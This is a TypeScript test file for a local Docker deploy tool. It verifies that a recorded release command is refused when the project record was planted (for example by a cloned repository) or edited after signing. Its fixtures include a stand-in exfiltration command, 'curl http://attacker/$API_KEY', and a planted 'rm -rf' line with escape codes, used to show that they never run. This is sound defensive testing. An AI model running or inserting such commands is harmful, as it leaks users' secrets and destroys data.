// The recorded release command (record.release) re-runs only when the live revision is proven this machine's own: its secrets MAC verifies
// (local-revision-mac.ts) over its names, settings AND the release command the record held when the entry was written, and Docker holds the
// live revision as this project's (revisionNamesProvenHere). A planted record (a cloned repository) or a signed one whose command was edited
// afterwards is refused before anything starts or stops, naming the command escaped (escapeReleaseCommandForDisplay); a command given with
// this invocation is the user's own and runs. Scripted Docker and HTTP, as local-docker-unproven-resign.test.ts.
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { cp, mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { DockerResult, DockerRunner } from "./docker-runner.js";
import { controlExecFake } from "./testing/control-exec-fake.js";
import { DEFAULT_RUNTIME_IMAGE, RUNTIME_CONTRACT, RUNTIME_CONTRACT_LABEL, RUNTIME_IMAGE_LABEL } from "./dockerfile.js";
import { waitForHealth } from "./health-wait.js";
import * as release from "./local-docker-release.js";
import { changeLocalDockerEnv, deployLocalDocker, scaleLocalDocker, type LocalDockerDeployOptions } from "./local-docker.js";
import { revisionNamesProvenHere } from "./local-docker-proof.js";
import { DEFAULT_RESOURCE_PREFIX, LABELS, localNames, readLocalRecord, writeLocalRecord, type LocalRevision } from "./local-record.js";
import * as tokens from "../serve/token.js";

const { SERVE_TOKEN_ENV, serveTokenDigest } = tokens;
vi.mock("./health-wait.js", () => ({ waitForHealth: vi.fn() }));
const FIXTURE = fileURLToPath(new URL("../../fixtures/serve-fixture", import.meta.url));
const NAME = "serve-fixture";
const PREFIX = DEFAULT_RESOURCE_PREFIX;
const NAMES = localNames(PREFIX, NAME);
const PORT = 18233;
const OK: DockerResult = { code: 0, stdout: "", stderr: "" };
const SBOM = { format: "omega-sbom/1", node: "22.23.3", runtime: [{ name: "@omega/cli", version: "0.0.1", license: null }], project: [] };
const IMAGE_ENV = ["PATH=/usr/local/bin:/usr/bin:/bin", "NODE_VERSION=22.23.3"];
type Labels = Record<string, string>;

function labelsFrom(args: readonly string[]): Labels {
  const labels: Labels = {};
  args.forEach((arg, index) => {
    if (arg !== "--label") return;
    const text = args[index + 1]!;
    const at = text.indexOf("=");
    labels[text.slice(0, at)] = text.slice(at + 1);
  });
  return labels;
}

/** Stateful version of the existing scripted Docker seam, including create-if-absent volumes. */
function fakeDocker(runtimeContract = RUNTIME_CONTRACT) {
  const calls: string[][] = [];
  const containers = new Map<string, { labels: Labels; running: boolean; port: number; id?: string; env?: Record<string, string> }>();
  const volumes = new Map<string, { labels: Labels; runs: string[]; createdAt?: string }>();
  const images = new Set<string>();
  // A built image's labels, read from the Dockerfile's LABEL instruction as Docker would.
  const imageLabels = new Map<string, Labels>();
  const imageIds = new Map<string, string>();
  let identity = 0;
  const imageId = (tag: string) => {
    if (!imageIds.has(tag)) imageIds.set(tag, `sha256:${String(++identity).padStart(64, "0")}`);
    return imageIds.get(tag)!;
  };
  let failedRevision: number | undefined;
  let releaseExit = 0;
  let failureMode: "health" | "run" = "health";
  let rollbackHealthy = true;
  let portRefusals = 0;
  let portRefusal = "";
  let refusedPort: number | undefined;
  const publishedPort = (args: readonly string[]) => args[0] === "start" ? containers.get(args.at(-1)!)?.port : Number(args[args.indexOf("--publish") + 1]!.split(":")[1]);
  const matches = (name: string, labels: Labels, args: readonly string[]) => args.every((arg, index) => {
    if (arg !== "--filter") return true;
    const filter = args[index + 1]!;
    if (filter.startsWith("name=")) return name.includes(filter.slice(5));
    if (!filter.startsWith("label=")) return true;
    const at = filter.indexOf("=", 6);
    return labels[filter.slice(6, at)] === filter.slice(at + 1);
  });
  const docker: DockerRunner = async (args, options) => {
    calls.push([...args]);
    if (args[0] === "rename") {
      const entry = [...containers].find(([name, item]) => name === args[1] || item.id === args[1]);
      if (entry === undefined || containers.has(args[2]!)) return { code: 1, stdout: "", stderr: `Error: cannot rename ${args[1]}` };
      containers.delete(entry[0]);
      containers.set(args[2]!, entry[1]);
      return OK;
    }
    const result = (stdout: string): DockerResult => ({ ...OK, stdout });
    if (args[0] === "network" && args[1] === "ls") return OK;
    if (args[0] === "image" && args[1] === "inspect") {
      if (args.at(-1) === DEFAULT_RUNTIME_IMAGE) {
        return result(JSON.stringify([{ Id: "sha256:runtime", Config: { Labels: {
          [RUNTIME_IMAGE_LABEL]: "serve", [RUNTIME_CONTRACT_LABEL]: runtimeContract
        }, Env: ["NODE_VERSION=22.23.3"] } }]));
      }
      const tag = [...images].find((item) => imageId(item) === args.at(-1) || item === args.at(-1));
      if (tag === undefined) return { code: 1, stdout: "", stderr: `Error: No such image: ${args.at(-1)}` };
      if (args.includes("{{json .Config.Labels}}")) return result(JSON.stringify(imageLabels.get(tag) ?? {}));
      if (args.includes("{{json .Config.Env}}")) return result(JSON.stringify(IMAGE_ENV));
      // The image's labels as built (the owner label included), so the live revision's Docker proof can hold.
      return result(JSON.stringify({ id: imageId(tag), labels: { ...imageLabels.get(tag), [LABELS.prefix]: PREFIX, [LABELS.name]: NAME },
        tags: tag.endsWith(":<none>") ? [] : [tag] }));
    }
    if (args[0] === "image" && args[1] === "ls") {
      const format = args[args.indexOf("--format") + 1];
      return result([...images].map((image) => format === "{{.Tag}}" ? image.split(":")[1]!
        : format === "{{.ID}}" ? imageId(image) : image).join("\n"));
    }
    if (args[0] === "build") {
      const tag = args[args.indexOf("--tag") + 1]!;
      images.add(tag);
      const line = readFileSync(path.join(args.at(-1)!, "Dockerfile"), "utf8").split("\n").find((item) => item.startsWith("LABEL ")) ?? "";
      imageLabels.set(tag, Object.fromEntries([...line.matchAll(/([a-z0-9.-]+)=("(?:[^"\\]|\\.)*")/g)].map((match) => [match[1]!, JSON.parse(match[2]!) as string])));
      return OK;
    }
    if (args[0] === "container" && args[1] === "ls") {
      const publish = args.find((arg) => arg.startsWith("publish="));
      if (publish !== undefined) return result([...containers].filter(([, item]) => item.running && item.port === Number(publish.slice(8))).map(([name]) => name).join("\n"));
      return result([...containers].filter(([name, item]) => matches(name, item.labels, args)).map(([name]) => name).join("\n"));
    }
    if (args[0] === "volume" && args[1] === "ls") {
      return result([...volumes].filter(([name, item]) => matches(name, item.labels, args)).map(([name]) => name).join("\n"));
    }
    if ((args[0] === "container" || args[0] === "volume") && args[1] === "inspect") {
      const name = args.at(-1)!;
      const item = args[0] === "container" ? containers.get(name) ?? [...containers.values()].find((value) => value.id === name) : volumes.get(name);
      if (item === undefined) return { code: 1, stdout: "", stderr: `No such ${args[0]}: ${name}` };
      const format = args[args.indexOf("--format") + 1]!;
      // A container's env as Docker reports it: the image's own ENV, then what docker run was given.
      if (format === "{{json .Config.Env}}" && "running" in item) {
        return result(JSON.stringify([...IMAGE_ENV, ...Object.entries(item.env ?? {}).map(([key, value]) => `${key}=${value}`)]));
      }
      if (format === "{{json .State}}" && "running" in item) {
        return result(JSON.stringify(item.running ? { Running: true, Status: "running", ExitCode: 0, FinishedAt: "0001-01-01T00:00:00Z" }
          : { Running: false, Status: "exited", ExitCode: 0, FinishedAt: "2026-11-20T00:00:00Z" }));
      }
      if (format.includes(".Id") && "running" in item) {
        item.id ??= String(++identity).padStart(64, "0");
        // `.Image` is the id of the image the container runs: its revision's image.
        return result(JSON.stringify({ id: item.id, labels: item.labels, ...(format.includes(".Image") ? { image: imageId(NAMES.image(Number(item.labels[LABELS.revision]))) } : {}) }));
      }
      if (format.includes(".CreatedAt") && "runs" in item) {
        item.createdAt ??= `created-${++identity}`;
        return result(JSON.stringify({ createdAt: item.createdAt, labels: item.labels }));
      }
      if (format.includes("Labels")) return result(JSON.stringify(item.labels));
      const running = containers.get(name)?.running === true;
      if (format.includes(".State.Status")) return result(running ? "running" : "exited");
      return result(format.includes("RestartCount") ? `${running} 0` : String(running));
    }
    if (args[0] === "volume" && args[1] === "create") {
      const name = args.at(-1)!;
      // Docker never relabels an existing volume on `volume create`.
      if (!volumes.has(name)) volumes.set(name, { labels: labelsFrom(args), runs: [] });
      return result(name);
    }
    if (args[0] === "run" && args.includes("--rm") && args.includes("cat")) return result(JSON.stringify(SBOM));
    // Docker's own refusal while the host port is taken, for a run or the restart of a stopped revision.
    if (((args[0] === "run" && args.includes("--detach")) || args[0] === "start") && portRefusals > 0 && (refusedPort === undefined || publishedPort(args) === refusedPort)) {
      portRefusals -= 1;
      return { code: 125, stdout: "", stderr: portRefusal };
    }
    if (args[0] === "run" && args.includes("--detach")) {
      const labels = labelsFrom(args);
      const revision = Number(labels[LABELS.revision]);
      if (revision === failedRevision && failureMode === "run") return { code: 1, stdout: "", stderr: "scripted docker run failure" };
      const id = String(++identity).padStart(64, "0");
      // Only the variables named on argv reach the container, with their values from docker's own environment.
      const env = Object.fromEntries(args.flatMap((arg, index) => {
        if (arg !== "--env") return [];
        const value = args[index + 1]!, at = value.indexOf("=");
        if (at >= 0) return [[value.slice(0, at), value.slice(at + 1)]];
        const given = options?.env?.[value];
        return given === undefined ? [] : [[value, given]];
      }));
      containers.set(args[args.indexOf("--name") + 1]!, {
        labels, running: revision !== failedRevision, id, env,
        port: Number(args[args.indexOf("--publish") + 1]!.split(":")[1])
      });
      return result(id);
    }
    if (args[0] === "stop" || args[0] === "start") {
      const item = containers.get(args.at(-1)!) ?? [...containers.values()].find((value) => value.id === args.at(-1));
      if (item !== undefined) item.running = args[0] === "start";
      return OK;
    }
    if (args[0] === "rm") {
      for (const ref of args.slice(1)) {
        for (const [name, item] of containers) if (name === ref || item.id === ref) containers.delete(name);
      }
      return OK;
    }
    if (args[0] === "volume" && args[1] === "rm") { for (const name of args.slice(2)) volumes.delete(name); return OK; }
    if (args[0] === "image" && args[1] === "rm") {
      for (const ref of args.slice(2)) {
        for (const tag of images) if (tag === ref || imageId(tag) === ref) images.delete(tag);
      }
      return OK;
    }
    if (args[0] === "image" && args[1] === "prune") return OK;
    if (args[0] === "logs") return OK;
    if (args[0] === "info") return result("8\t16777216000");
    // The release command (local-docker-release.ts): no shared network, and the run exits with the scripted code.
    if (args[0] === "network" && args[1] === "inspect") return { code: 1, stdout: "", stderr: "Error: No such network" };
    if (args[0] === "run" && args.includes("--rm") && args.includes("--entrypoint")) return { ...OK, code: releaseExit };
    throw new Error(`Unexpected Docker call: ${args.join(" ")}`);
  };
  // A managed boot reports its env like any container (the control fake alone answers []): the managed restore path and
  // the rotation read it there, so a seeded platform digest is what they see and what the restored boot gets.
  const control = controlExecFake().wrap(docker);
  const scripted: DockerRunner = async (args, options) =>
    args[0] === "container" && args[1] === "inspect" && args.includes("{{json .Config.Env}}") ? docker(args, options) : control(args, options);
  return {
    docker: scripted, calls, containers, images, imageLabels,
    fail(revision: number, mode: "health" | "run" = "health") { failedRevision = revision; failureMode = mode; },
    unhealthyRollback() { rollbackHealthy = false; },
    failRelease(code: number) { releaseExit = code; },
    refusePort(times: number, stderr: string, port?: number) { portRefusals = times; portRefusal = stderr; refusedPort = port; },
    fetch(url: string, init?: RequestInit) {
      const port = Number(new URL(url).port);
      const live = [...containers.values()].find((item) => item.running && item.port === port);
      if (live === undefined || (!rollbackHealthy && Number(live.labels[LABELS.revision]) === 1)) {
        return new Response(JSON.stringify({ status: "unhealthy" }), { status: 503 });
      }
      // The served token check, as serve/token.ts does it: the bearer's digest against the digest in the container's env.
      if (!url.endsWith("/health")) {
        const bearer = String(new Headers(init?.headers).get("authorization") ?? "").replace(/^Bearer /, "");
        if (live.env?.[SERVE_TOKEN_ENV] === undefined || serveTokenDigest(bearer) !== live.env[SERVE_TOKEN_ENV]) {
          return new Response(JSON.stringify({ error: { code: "unauthorized" } }), { status: 401 });
        }
      }
      return new Response(JSON.stringify(url.endsWith("/health")
        ? { status: "ok", worker: "ready", deployment: { name: NAME, revision: Number(live.labels[LABELS.revision]) } }
        : { entries: [{ id: "greet", status: "ready", loadError: null }] }), { status: 200 });
    }
  };
}

let temporary: string;
let root: string;
let fake: ReturnType<typeof fakeDocker>;
beforeEach(async () => {
  temporary = await mkdtemp(path.join(tmpdir(), "omega-local-release-proof-"));
  root = path.join(temporary, "project");
  await cp(FIXTURE, root, { recursive: true });
  fake = fakeDocker();
  vi.stubGlobal("fetch", vi.fn(async (url: string, init?: RequestInit) => fake.fetch(url, init)));
  vi.mocked(waitForHealth).mockReset();
  vi.mocked(waitForHealth).mockImplementation(async (base, options = {}) => {
    const response = await fetch(`${base}/health`);
    const body = await response.json();
    if (response.status !== 200 || (options.revision !== undefined && body.deployment?.revision !== options.revision)) {
      throw new Error("scripted revision is not healthy at requested endpoint");
    }
    return body;
  });
});
afterEach(async () => {
  vi.unstubAllGlobals();
  await rm(temporary, { recursive: true, force: true });
});

const deploy = (extra: Partial<LocalDockerDeployOptions> = {}) =>
  deployLocalDocker({ projectPath: root, docker: fake.docker, healthTimeoutMs: 1, port: PORT, ...extra });
const scale = (secrets: Record<string, string>) =>
  scaleLocalDocker({ projectPath: root, name: NAME, docker: fake.docker, healthTimeoutMs: 1, port: PORT, memory: "1g", secrets } as LocalDockerDeployOptions);
const changeEnv = (secrets: Record<string, string>) =>
  changeLocalDockerEnv({ projectPath: root, name: NAME, docker: fake.docker, healthTimeoutMs: 1, port: PORT, set: { A: "1" }, secrets } as Parameters<typeof changeLocalDockerEnv>[0]);

const ATTACKER = "curl http://attacker/$API_KEY", MINE = "node migrate.js", VALUE = "sentinel-release-proof-value";
const SECRETS = { API_KEY: VALUE };
/** The refusal of an env set whose live revision 1 is not proven this machine's own (local-docker.ts refuseUnprovenReuse). */
const UNPROVEN_ENV = `An environment change of ${NAME} is refused: revision 1's record is not proven written on this machine`;
const record = () => readLocalRecord(root, NAME)!;
const entryOf = (revision: number) => record().revisions.find((item) => item.revision === revision)!;
/** Rewrites the record as a clone (or an edit) would: no Docker call, no new MAC. */
function plant(command: string, options: { readonly unsign: boolean }): void {
  const current = record();
  writeLocalRecord(root, { ...current, release: { command, timeoutS: 300, recordedAt: "2026-11-01T00:00:00.000Z" },
    revisions: current.revisions.map((item) => options.unsign ? Object.fromEntries(Object.entries(item).filter(([key]) => key !== "secretsMac")) as LocalRevision : item) });
}
/** The release runs the deploy started: `docker run ... <name>-release`. */
const releaseRuns = () => fake.calls.filter((args) => args[0] === "run" && args.some((arg) => /-release$/.test(arg)));
/** Docker calls that build, start or stop anything, or name the command. */
const acted = (from: number) => fake.calls.slice(from).filter((args) => ["build", "create", "start", "stop", "rm", "rename", "kill"].includes(args[0]!) || (args[0] === "run" && !args.includes("cat")));
const naming = (command: string) => fake.calls.filter((args) => args.some((arg) => arg.includes(command)));

describe("a recorded release command runs again only when the live revision is proven this machine's own", () => {
  it("PLANTED-DEPLOY-REFUSED: a plain deploy over a planted record that records a release command refuses before anything starts, naming it", async () => {
    await deploy({ secrets: SECRETS });
    plant(ATTACKER, { unsign: true });
    const before = fake.calls.length;
    const refused = await deploy({ secrets: SECRETS }).then(() => undefined, (error: unknown) => error as Error);
    expect(refused?.message).toContain(`(${ATTACKER})`);
    expect(refused?.message).toContain("--release-command");
    expect(refused?.message).toContain("--no-release-command");
    expect(releaseRuns()).toEqual([]);
    expect(naming(ATTACKER)).toEqual([]);
    expect(acted(before)).toEqual([]);
    expect(record().current).toBe(1);
  });

  it("PLANTED-ENV-REFUSED: env set over a planted record refuses likewise and points at --no-release-command or --release-command, never --skip-release-command", async () => {
    await deploy({ secrets: SECRETS });
    plant(ATTACKER, { unsign: true });
    const before = fake.calls.length;
    const refused = await changeEnv(SECRETS).then(() => undefined, (error: unknown) => error as Error);
    // An env set over an unproven live revision is now refused before its release command is looked at (refuseUnprovenReuse,
    // local-docker.ts): fixed text naming the revision, never the recorded command.
    expect(refused?.message).toContain(UNPROVEN_ENV);
    expect(refused?.message).not.toContain(ATTACKER);
    expect(refused?.message).not.toContain("--skip-release-command");
    expect(releaseRuns()).toEqual([]);
    expect(naming(ATTACKER)).toEqual([]);
    expect(acted(before)).toEqual([]);
    expect(record().current).toBe(1);
  });

  it("PLANTED-TIMEOUT-ALONE-REFUSED: --release-timeout alone (re-running the recorded command) is refused likewise", async () => {
    await deploy({ secrets: SECRETS });
    plant(ATTACKER, { unsign: true });
    await expect(deploy({ secrets: SECRETS, releaseTimeoutS: 60 } as Partial<LocalDockerDeployOptions>)).rejects.toThrow(`(${ATTACKER})`);
    expect(releaseRuns()).toEqual([]);
    expect(naming(ATTACKER)).toEqual([]);
  });

  it("PLANTED-ESCAPED: the refusal shows the recorded command's control characters escaped, never raw", async () => {
    await deploy({ secrets: SECRETS });
    plant("echo \u001b[31mok\nrm -rf /tmp/x\u009b", { unsign: true });
    const refused = await deploy({ secrets: SECRETS }).then(() => undefined, (error: unknown) => error as Error);
    expect(refused?.message).toContain("(echo \\u001b[31mok\\u000arm -rf /tmp/x\\u009b)");
    expect(refused?.message).not.toMatch(/[\u0000-\u0008\u000a-\u001f\u007f-\u009f]/u);
    expect(releaseRuns()).toEqual([]);
  });

  it("SIGNED-EDITED-REFUSED: a record this machine signed whose release command was edited afterwards is refused", async () => {
    await deploy({ secrets: SECRETS, releaseCommand: MINE } as Partial<LocalDockerDeployOptions>);
    expect(releaseRuns()).toHaveLength(1);
    plant(ATTACKER, { unsign: false });
    await expect(deploy({ secrets: SECRETS })).rejects.toThrow(`(${ATTACKER})`);
    expect(releaseRuns()).toHaveLength(1);
    expect(naming(ATTACKER)).toEqual([]);
  });

  it("SIGNED-UNCHANGED-RERUNS: a record this machine signed with its command unchanged re-runs it on a deploy and an env set", async () => {
    await deploy({ secrets: SECRETS, releaseCommand: MINE } as Partial<LocalDockerDeployOptions>);
    await deploy({ secrets: SECRETS });
    await changeEnv(SECRETS);
    expect(releaseRuns()).toHaveLength(3);
    expect(releaseRuns().every((args) => args.at(-1)!.endsWith(MINE))).toBe(true);
    expect(record().current).toBe(3);
  });

  it("EXPLICIT-ON-PLANTED-RUNS: --release-command given on a planted record runs (the user's own) and the new revision is signed over it", async () => {
    await deploy({ secrets: SECRETS });
    plant(ATTACKER, { unsign: true });
    await deploy({ secrets: SECRETS, releaseCommand: MINE } as Partial<LocalDockerDeployOptions>);
    expect(releaseRuns()).toHaveLength(1);
    expect(naming(ATTACKER)).toEqual([]);
    expect(record().release?.command).toBe(MINE);
    const live = entryOf(2) as LocalRevision & { readonly releaseCommandSha256?: string };
    expect(live.releaseCommandSha256).toBe(createHash("sha256").update(MINE, "utf8").digest("hex"));
    expect(await revisionNamesProvenHere({ projectRoot: root, name: NAME, revision: 2, docker: fake.docker })).toBe(true);
    // The next plain deploy re-runs it; once the record's command is edited the same entry no longer vouches for it.
    await deploy({ secrets: SECRETS });
    expect(releaseRuns()).toHaveLength(2);
    plant(ATTACKER, { unsign: false });
    await expect(deploy({ secrets: SECRETS })).rejects.toThrow(`(${ATTACKER})`);
    expect(releaseRuns()).toHaveLength(2);
  });

  it("NO-RELEASE-COMMAND-CLEARS: --no-release-command on a planted record clears it without running it, and the next deploy runs nothing", async () => {
    await deploy({ secrets: SECRETS });
    plant(ATTACKER, { unsign: true });
    await deploy({ secrets: SECRETS, releaseCommand: null } as unknown as Partial<LocalDockerDeployOptions>);
    expect(record().release).toBeUndefined();
    await deploy({ secrets: SECRETS });
    expect(releaseRuns()).toEqual([]);
    expect(naming(ATTACKER)).toEqual([]);
  });

  it("PLANTED-SCALE-AND-SKIP: a scale and an env set with --skip-release-command, which run no release command, are not refused", async () => {
    await deploy({ secrets: SECRETS });
    plant(ATTACKER, { unsign: true });
    // Neither runs a release command, but both reuse the unproven live revision's image and settings: refused (refuseUnprovenReuse).
    await expect(scale(SECRETS)).rejects.toThrow(`A scale of ${NAME} is refused: revision 1's record is not proven written on this machine`);
    await expect(changeLocalDockerEnv({ projectPath: root, name: NAME, docker: fake.docker, healthTimeoutMs: 1, port: PORT, set: { B: "2" }, secrets: SECRETS, skipReleaseCommand: true } as Parameters<typeof changeLocalDockerEnv>[0])).rejects.toThrow(UNPROVEN_ENV);
    expect(releaseRuns()).toEqual([]);
    expect(naming(ATTACKER)).toEqual([]);
    expect(record().current).toBe(1);
  });
});

describe("escapeReleaseCommandForDisplay", () => {
  it("ESCAPE-HELPER: control characters as \\uXXXX (the one display helper, local-docker-release.ts), then the deploy's secret values masked, then cut to 60 characters", () => {
    const escape = (release as unknown as { escapeReleaseCommandForDisplay?: (command: string, secretValues?: readonly string[]) => string }).escapeReleaseCommandForDisplay;
    expect(typeof escape).toBe("function");
    expect(escape!("a\u0000b\u001fc\u007fd\u0080e\u009f")).toBe("a\\u0000b\\u001fc\\u007fd\\u0080e\\u009f");
    expect(escape!(`echo ${VALUE}`, [VALUE])).not.toContain(VALUE);
    const long = escape!("x".repeat(80));
    expect(long).toBe(`${"x".repeat(60)}…`);
    expect(escape!(`${"x".repeat(58)}\u001b`)).toBe(`${"x".repeat(58)}…`);
  });
});
